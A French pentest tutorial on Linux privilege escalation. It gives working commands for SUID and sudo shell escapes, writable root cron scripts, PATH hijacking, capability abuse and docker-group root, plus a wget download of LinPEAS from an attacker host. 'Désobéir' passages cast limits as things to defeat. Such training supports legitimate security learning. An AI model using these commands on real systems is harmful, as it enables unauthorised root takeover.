---
titre: "Linux — Escalade de privilèges"
theme: "Systèmes / Linux"
niveau: "Intermédiaire → Avancé"
langue: fr
salles_liees:
  - "Linux Fundamentals Part 2"
  - "Linux Shells"
tags: [linux, privesc, suid, sudo, gtfobins, cron, capabilities, path, escalade]
maj: 2026-09-20
---

# Linux — Escalade de privilèges

> **En une phrase.** Tu entres presque toujours sur une machine comme utilisateur
> ordinaire. L'escalade de privilèges (*privesc*), c'est l'art de devenir **root** en
> exploitant non pas le mot de passe — qu'on ne casse presque jamais — mais les
> **erreurs de configuration** que l'administrateur a laissées derrière lui.

**Analogie directrice.** Tu es un intrus déjà entré dans l'immeuble, mais coincé au
sous-sol avec un badge de stagiaire. L'escalade, ce n'est pas fracturer le bureau du
directeur : c'est trouver la porte que le concierge a laissée entrouverte, la clé oubliée
sous un pot de fleurs, le monte-charge que personne n'a pensé à verrouiller. Root ne se
défonce pas — il se **cueille** dans les négligences.

> **Le principe fondateur.** La sécurité d'un système n'est pas celle de son mot de passe
> root, mais celle de son **maillon le plus faible**. Un seul script inscriptible, un seul
> binaire SUID mal choisi, une seule ligne trop généreuse dans `sudoers` suffit. Le travail
> de l'agent est une **énumération méthodique** de tous les maillons.

---

## 1. La méthode : énumérer avant d'exploiter

90 % de l'escalade, c'est de la **reconnaissance**. On ne devine pas la faille, on la
trouve en passant la machine au peigne fin. Le réflexe d'ouverture, dans l'ordre :

```bash
whoami                              # qui suis-je ?
id                                  # mes UID/GID et surtout mes GROUPES
sudo -l                             # que puis-je lancer en root ? (LE premier test)
hostname; uname -a                  # quel système, quel noyau (versions = CVE)
cat /etc/os-release                 # quelle distribution
ps aux                              # qu'est-ce qui tourne, sous quelle identité
netstat -tulpn 2>/dev/null || ss -tulpn  # quels services écoutent
cat /etc/crontab                    # tâches planifiées système
env                                 # variables d'environnement (secrets, PATH)
```

**L'automatisation — LinPEAS.** À la main c'est long ; les outils dédiés passent tout en
revue en quelques secondes. Le standard est **LinPEAS** :

```bash
# Sur la machine d'attaque, on sert le script :
python3 -m http.server 8000
# Sur la cible :
cd /tmp
wget http://IP_ATTAQUANT:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee resultat.txt      # exécuter ET garder une copie
```

> **Penser comme un agent.** LinPEAS surligne en **rouge/jaune** les pistes les plus
> prometteuses (`95% probable`) : SUID inhabituels, sudo exploitables, mots de passe
> traînants, tâches cron modifiables. Mais **ne jamais faire une confiance aveugle à
> l'outil** : il rate des choses, et surtout il ne *comprend* pas le contexte. L'œil humain
> qui a lu ce chapitre repère des chemins que LinPEAS ignore. L'outil accélère
> l'énumération ; il ne remplace pas le raisonnement.

> **Alternatives** : `LinEnum`, `linux-smart-enumeration` (lse.sh), `pspy` (espionne les
> processus et les cron **sans être root** — précieux pour voir un cron root s'exécuter).

---

## 2. Binaires SUID — le grand classique

Rappel du chapitre 01 : un binaire **SUID** s'exécute avec les droits de son
**propriétaire**, pas de celui qui le lance. Si un programme appartenant à root a le bit
SUID **et** qu'on peut détourner son comportement, on exécute du code **en tant que root**.

```bash
# Chasser tous les binaires SUID appartenant à root :
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null      # équivalent
```

Une permission `rws` (le `s` à la place du `x` du propriétaire) signale le SUID :

```
-rwsr-xr-x 1 root root 40128 ... /usr/bin/passwd
   ↑
   s = SUID : ce binaire s'exécute en tant que root
```

**La démarche :** pour chaque SUID inhabituel trouvé, on consulte **GTFOBins**
(gtfobins.github.io), une base qui répertorie, pour des centaines de binaires courants,
**comment les détourner** pour lire un fichier protégé, écrire, ou obtenir un shell.

Exemples parmi les plus fréquents :

```bash
# Si find est SUID :
./find . -exec /bin/sh -p \; -quit
# Si cp est SUID : on écrase /etc/passwd ou on lit /etc/shadow
# Si nmap (ancien) est SUID :
nmap --interactive        # puis  !sh
# Si bash est SUID :
./bash -p                  # -p = préserver les privilèges → shell root
```

> **Le `-p` qui change tout.** Beaucoup de shells **abandonnent** volontairement les
> privilèges SUID au démarrage (mesure de sécurité). L'option `-p` (`bash -p`, `/bin/sh -p`)
> **force la conservation** de l'UID effectif. C'est un cas d'école de **désobéissance** :
> le système essaie de te retirer le privilège, tu lui dis « non, garde-le ».

> **Côté défense.** Auditer régulièrement la liste des SUID, retirer le bit des binaires
> qui n'en ont pas besoin (`chmod u-s`), et se méfier de tout SUID hors de la liste
> standard du système.

---

## 3. `sudo` mal configuré — la porte royale

`sudo -l` liste ce que l'utilisateur courant peut exécuter en root. **C'est le tout
premier test à faire.** Trois grands cas d'exploitation :

### 3.1 Une commande précise autorisée en sudo

```
User ablo may run the following commands:
    (root) NOPASSWD: /usr/bin/vim
```

Ici, `ablo` peut lancer `vim` en root **sans mot de passe**. Or vim peut ouvrir un shell.
D'après GTFOBins :

```bash
sudo vim -c ':!/bin/bash'      # → shell root
```

La liste des programmes exploitables ainsi est immense : `vim`, `less`, `more`, `man`,
`awk`, `find`, `python`, `perl`, `nmap`, `tar`, `zip`… Presque tout programme un peu
puissant sait, d'une manière ou d'une autre, lancer une commande. **GTFOBins donne la
recette pour chacun.**

### 3.2 `sudo ALL` ou wildcard trop large

```
    (ALL : ALL) ALL
```

L'utilisateur peut tout faire en root : `sudo su` ou `sudo -i` et c'est fini.

### 3.3 Contournements avancés

```bash
# LD_PRELOAD (si env_keep contient LD_PRELOAD dans sudoers) :
# on compile une bibliothèque malveillante et on la précharge
sudo LD_PRELOAD=/tmp/shell.so une_commande_autorisée

# CVE sudo (Baron Samedit, CVE-2021-3156) : dépassement de tampon
# affectant sudo < 1.9.5p2 — root sans aucune permission sudo.
sudo --version        # vérifier la version d'abord
```

> **Penser comme un agent.** `sudo -l` n'énumère pas que des « droits » — il énumère des
> **erreurs de jugement de l'administrateur**. Autoriser `sudo tar` « juste pour les
> sauvegardes » ouvre en réalité un shell root complet, parce que `tar` peut exécuter une
> commande via `--checkpoint-action`. L'administrateur pense donner une clé ; il donne le
> trousseau. Toujours croiser chaque ligne de `sudo -l` avec GTFOBins.

---

## 4. Tâches cron exploitables

Un cron qui tourne **en tant que root** et exécute un script **que tu peux modifier** =
root garanti dans le délai du cron.

```bash
cat /etc/crontab                          # cron système (montre l'utilisateur)
ls -la /etc/cron.d/ /etc/cron.daily/
# Repérer un script inscriptible lancé par root :
find / -writable -type f 2>/dev/null | grep -vE "^/proc|^/sys"
```

Si `/etc/crontab` contient `* * * * * root /opt/backup.sh` et que `/opt/backup.sh` est
inscriptible :

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/backup.sh
# Attendre une minute, puis :
/tmp/rootbash -p                          # shell root
```

> **Deux pièges de cron à exploiter.**
> 1. **Chemin relatif dans un cron root.** Si le cron appelle `backup.sh` (sans chemin
>    absolu) et que tu contrôles le `PATH`, tu places ton propre `backup.sh` en tête de
>    `PATH` (voir §5).
> 2. **Wildcard dans un `tar`/`chown` de cron** (`tar -czf sauv.tgz *`). Tu déposes dans le
>    dossier des fichiers nommés comme des **options** (`--checkpoint-action=exec=sh`), et
>    `tar` les interprète comme des arguments. C'est l'*injection par wildcard*.

> **pspy** permet de **voir** ces cron s'exécuter en temps réel sans être root — idéal pour
> découvrir un cron caché qui n'apparaît pas dans `crontab -l`.

---

## 5. Détournement de PATH (*PATH hijacking*)

Le `PATH` est la liste des dossiers où le shell cherche les commandes. Si un programme
privilégié appelle une commande **sans chemin absolu** (`service` au lieu de
`/usr/sbin/service`), on peut lui faire exécuter **notre** version.

```bash
# Un binaire SUID appelle "service" sans chemin absolu ?
cd /tmp
echo '/bin/bash -p' > service            # notre faux "service"
chmod +x service
export PATH=/tmp:$PATH                    # on met /tmp en TÊTE du PATH
/chemin/vers/le/binaire_suid             # il exécute NOTRE service → root
```

> **Désobéir — le principe.** Le programme fait confiance au `PATH` pour trouver ses
> outils. Mais le `PATH` est une **variable que tu contrôles**. On te dit « ce binaire
> appelle la commande système `service` » — tu réponds « d'accord, mais *ma* définition de
> `service` passera avant la sienne ». La confiance implicite est la faille.

---

## 6. Capabilities Linux

Les *capabilities* découpent les super-pouvoirs de root en droits fins. Certaines,
attribuées à un binaire, permettent une escalade directe.

```bash
getcap -r / 2>/dev/null                   # lister les binaires avec capabilities
```

La plus dangereuse : `cap_setuid`. Exemple avec Python :

```
/usr/bin/python3 = cap_setuid+ep
```

```bash
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'   # → root
```

`cap_dac_read_search` permet de lire n'importe quel fichier (donc `/etc/shadow`).
GTFOBins couvre aussi les capabilities.

---

## 7. Appartenance à des groupes puissants

Les groupes de l'utilisateur (`id`) sont parfois une escalade directe :

| Groupe | Pourquoi c'est root |
|---|---|
| `sudo` / `wheel` / `admin` | Peut exécuter des commandes en root (voir §3) |
| `docker` | Le démon Docker tourne en root : `docker run -v /:/mnt -it alpine chroot /mnt sh` monte tout le disque hôte en root |
| `lxd` / `lxc` | Créer un conteneur privilégié qui monte le disque hôte |
| `disk` | Accès brut aux disques : lire `/etc/shadow` via `debugfs`, ou écrire directement |
| `adm` | Lecture de tous les logs (récolte d'informations, mots de passe loggés) |

> **Penser comme un agent — le groupe `docker`.** C'est l'escalade la plus élégante qui
> soit. Aucune faille, aucun exploit : le groupe `docker` est **par conception** équivalent
> à root, parce qu'il pilote un démon qui, lui, est root. Un administrateur qui ajoute un
> collègue au groupe `docker` « pour qu'il puisse lancer des conteneurs » vient de lui
> donner root sans le savoir :
>
> ```bash
> docker run -v /:/mnt --rm -it alpine chroot /mnt sh
> ```

---

## 8. Autres vecteurs à connaître

| Vecteur | Test | Exploitation |
|---|---|---|
| **`/etc/passwd` inscriptible** | `ls -l /etc/passwd` | Ajouter une ligne root avec un mot de passe qu'on choisit (`openssl passwd`) |
| **`/etc/shadow` lisible** | `ls -l /etc/shadow` | Extraire le hash root et le casser (voir [[15-crypto-cassage-mots-de-passe]]) |
| **NFS `no_root_squash`** | `cat /etc/exports` | Monter le partage, y déposer un SUID depuis une machine où l'on est root |
| **Mots de passe traînants** | `grep -riE "password\|passwd" /var /etc /home 2>/dev/null` | Réutilisation sur root ou d'autres comptes |
| **Historique et config** | `cat ~/.bash_history ~/.*_history`, `.git/config` | Secrets tapés ou stockés |
| **Exploit noyau** | `uname -r` → chercher la CVE | Dernier recours (risque de crash) : DirtyPipe, DirtyCow… |

> **L'exploit noyau, en dernier.** Un exploit du noyau (DirtyCow, DirtyPipe) donne root de
> façon spectaculaire, mais il peut **planter la machine** — inacceptable en test
> d'intrusion sérieux, où l'on doit préserver la cible. On l'utilise seulement quand tout
> le reste a échoué, et jamais sur un système de production sans accord explicite.

---

## 9. Penser comme un agent — l'ordre de bataille

Après un accès, l'énumération d'escalade suit une priorité (du plus fréquent au plus rare) :

```
1. sudo -l                    → sudo mal configuré ? (GTFOBins)
2. id                         → groupe docker/lxd/disk/adm ?
3. find / -perm -4000         → SUID exploitable ? (GTFOBins)
4. getcap -r /                → capability dangereuse ?
5. cat /etc/crontab + pspy    → cron root modifiable ?
6. grep -r password           → identifiants réutilisables ?
7. ls -l /etc/passwd /etc/shadow  → fichiers critiques inscriptibles/lisibles ?
8. uname -a → CVE noyau       → dernier recours
```

Chaque ligne est une **hypothèse de négligence**. On les teste toutes, méthodiquement.
Une seule qui tient, et l'on passe de stagiaire à directeur.

---

## 10. Désobéir

- **On te dit « tu es un utilisateur limité ».** La limite n'est qu'une somme d'hypothèses
  de configuration. Chacune est testable, et une seule mal posée suffit à l'annuler.
- **On te dit « ce shell abandonne les privilèges ».** `bash -p` lui dit de les garder. La
  mesure de sécurité était optionnelle ; tu choisis l'option inverse.
- **On te dit « sudo est réservé aux administrateurs ».** Peut-être, mais `sudo -l` révèle
  qu'on t'a laissé *une* commande « inoffensive » — et cette commande sait ouvrir un shell.
  L'exception devient la règle.
- **On te dit « ce script n'est modifiable que par root ».** Vérifie-le vraiment
  (`ls -l`) au lieu de le croire. La moitié des escalades vient d'un `chmod` trop généreux
  que personne n'a relu.

> **Principe.** L'administrateur sécurise ce qu'il **voit** : le mot de passe root, le
> pare-feu, les mises à jour. L'agent attaque ce qu'il a **oublié** : le cron d'il y a deux
> ans, le SUID d'un outil de debug, le collègue ajouté au groupe docker. L'escalade de
> privilèges est la revanche de l'oubli sur l'intention.

---

## À retenir

1. **Énumérer d'abord**, exploiter ensuite. LinPEAS accélère, mais le raisonnement décide.
2. **`sudo -l` en premier** : croiser chaque ligne avec **GTFOBins**.
3. **`find / -perm -4000`** : chaque SUID hors-standard est une piste ; `bash -p` conserve
   les privilèges.
4. **`id`** : les groupes `docker`, `lxd`, `disk` sont root déguisés.
5. **Cron root + script inscriptible** = root dans le délai du cron.
6. **PATH hijacking** : un appel sans chemin absolu fait confiance à une variable que tu
   contrôles.
7. **Exploit noyau en dernier** : il peut tout casser.

---

## Voir aussi

- [[01-linux-ligne-de-commande]] — permissions, SUID, `find`, `sudo -l`
- [[02-linux-utilisateurs-processus]] — cron, services, groupes, `/etc/passwd`
- [[15-crypto-cassage-mots-de-passe]] — casser un hash root extrait de `/etc/shadow`
- [[10-shells-et-reverse-shells]] — stabiliser le shell avant d'escalader
- **Ressource externe** : GTFOBins (gtfobins.github.io) — la bible du détournement de binaires
